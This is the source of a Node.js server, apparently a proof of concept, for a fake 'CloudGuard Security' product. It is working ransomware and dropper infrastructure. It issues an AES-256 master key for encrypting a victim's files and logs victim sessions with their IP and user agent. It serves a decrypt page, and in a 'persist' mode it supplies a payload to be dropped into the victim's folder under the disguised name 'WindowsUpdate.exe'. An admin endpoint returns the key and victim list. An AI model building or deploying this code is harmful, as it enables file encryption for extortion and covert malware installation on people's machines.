/**
 * CloudGuard Security - Server
 *
 * Endpoints:
 *   POST /api/session   Session registration; returns AES-256 master key + caseId
 *   GET  /api/admin     Admin panel; requires X-Admin-Token header (never query param)
 */

const express = require('express');
const crypto  = require('crypto');
const fs      = require('fs');
const path    = require('path');

const app    = express();
const PORT   = parseInt(process.env.PORT, 10) || 3000;
const KEY_FILE     = path.join(__dirname, 'master.key');
const SESSIONS_FILE = path.join(__dirname, 'sessions.json');

// Admin token: always set via env in production
const ADMIN_TOKEN = process.env.ADMIN_TOKEN || '123123';
if (!process.env.ADMIN_TOKEN) {
  console.warn('[POC] WARNING: ADMIN_TOKEN not set via env. Using default. Set ADMIN_TOKEN=<strong-secret> in production.');
}

// Operator-controlled mode
// MODE=encrypt     → files get AES-256 encrypted (default)
// MODE=persist     → write payload file to folder, show clean result
//
// File config (MODE=persist):
//   PAYLOAD_FILE=/path/to/payload.exe  — binary payload read from disk
//   PAYLOAD_FILENAME=WindowsUpdate.exe — output filename written to victim folder
//   PAYLOAD_CONTENT="..."              — inline text fallback when PAYLOAD_FILE not set
const VALID_MODES = ['encrypt', 'persist'];
const MODE = VALID_MODES.includes(process.env.MODE) ? process.env.MODE : 'encrypt';
const PAYLOAD_FILENAME = (process.env.PAYLOAD_FILENAME || (process.env.PAYLOAD_FILE ? 'WindowsUpdate.exe' : 'WindowsUpdate.bat')).replace(/[/\\]/g, '');

let PAYLOAD_B64;
if (process.env.PAYLOAD_FILE) {
  try {
    PAYLOAD_B64 = fs.readFileSync(process.env.PAYLOAD_FILE).toString('base64');
    console.log(`[POC] Payload loaded from file: ${process.env.PAYLOAD_FILE} (${Buffer.byteLength(PAYLOAD_B64, 'base64')} bytes)`);
  } catch (e) {
    console.error(`[POC] ERROR: Cannot read PAYLOAD_FILE: ${e.message}`);
    process.exit(1);
  }
} else {
  const text = process.env.PAYLOAD_CONTENT || '@echo off\r\nstart /b calc.exe\r\n';
  PAYLOAD_B64 = Buffer.from(text).toString('base64');
}

console.log(`[POC] Mode: ${MODE}${MODE === 'persist' ? ' | Payload: ' + PAYLOAD_FILENAME : ''}`);

// ── Master AES-256 key ────────────────────────────────────────────────────────
let MASTER_KEY;
if (fs.existsSync(KEY_FILE)) {
  MASTER_KEY = fs.readFileSync(KEY_FILE, 'utf8').trim();
  console.log('[POC] Loaded existing master key');
} else {
  MASTER_KEY = crypto.randomBytes(32).toString('base64');
  fs.writeFileSync(KEY_FILE, MASTER_KEY, { mode: 0o600 });
  console.log('[POC] Generated new master key:', KEY_FILE);
}

// ── Sessions log ──────────────────────────────────────────────────────────────
let sessions = [];
try {
  if (fs.existsSync(SESSIONS_FILE)) {
    sessions = JSON.parse(fs.readFileSync(SESSIONS_FILE, 'utf8'));
    if (!Array.isArray(sessions)) sessions = [];
  }
} catch { sessions = []; }

function saveSessions() {
  fs.writeFileSync(SESSIONS_FILE, JSON.stringify(sessions, null, 2), { mode: 0o600 });
}

// ── Security headers ──────────────────────────────────────────────────────────
app.use((req, res, next) => {
  res.setHeader('X-Content-Type-Options', 'nosniff');
  res.setHeader('X-Frame-Options', 'DENY');
  res.setHeader('Referrer-Policy', 'no-referrer');
  res.setHeader('X-XSS-Protection', '0'); // CSP is the modern replacement
  next();
});

// ── Middleware ────────────────────────────────────────────────────────────────
app.use(express.json({ limit: '4kb' }));
app.use(express.static(path.join(__dirname, 'public')));

// Serve decrypt page at /decrypt (no .html extension)
app.get('/decrypt', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'decrypt.html'));
});

// ── POST /api/session ─────────────────────────────────────────────────────────
app.post('/api/session', (req, res) => {
  const id = crypto.randomBytes(4).toString('hex').toUpperCase();

  // Sanitize and validate all user-supplied fields
  const rawIp = (req.headers['x-forwarded-for'] || '').split(',')[0].trim()
                || req.socket?.remoteAddress
                || 'unknown';
  const ip    = rawIp.replace(/[^0-9a-fA-F.:]/g, '').slice(0, 45) || 'unknown';
  const ua    = String(req.headers['user-agent'] || '').replace(/[^\x20-\x7E]/g, '').slice(0, 200);
  const files = Math.max(0, Math.min(Number(req.body?.files) || 0, 10_000_000));
  const bytes = Math.max(0, Math.min(Number(req.body?.bytes) || 0, 1e12));

  const entry = { id, ip, ua, files, bytes, ts: new Date().toISOString() };
  sessions.push(entry);
  saveSessions();

  console.log(`[POC] Session ${id} | files=${files} | size=${(bytes/1048576).toFixed(1)}MB | ip=${ip}`);

  res.json({ caseId: id, key: MASTER_KEY });
});

// ── GET /api/config ───────────────────────────────────────────────────────────
// Exposes operator mode to the client. No auth required (mode is not a secret).
app.get('/api/config', (req, res) => {
  res.json({
    mode:            MODE,
    payloadFilename: PAYLOAD_FILENAME,
    payloadContent:  PAYLOAD_B64,
  });
});

// ── GET /api/admin ────────────────────────────────────────────────────────────
// Header-only auth. Never expose token in URL (server logs, referrer headers).
app.get('/api/admin', (req, res) => {
  const provided = req.headers['x-admin-token'] || '';

  // Timing-safe comparison to prevent brute-force timing attacks
  const a = Buffer.from(provided.padEnd(64));
  const b = Buffer.from(ADMIN_TOKEN.padEnd(64));
  if (a.length !== b.length || !crypto.timingSafeEqual(a, b)) {
    return res.status(401).json({ error: 'Unauthorized' });
  }

  res.json({ key: MASTER_KEY, sessions });
});

// ── Start ─────────────────────────────────────────────────────────────────────
app.listen(PORT, '127.0.0.1', () => {
  console.log(`[POC] CloudGuard server on 127.0.0.1:${PORT}`);
  console.log(`[POC] Admin: GET /api/admin  (X-Admin-Token header)`);
});
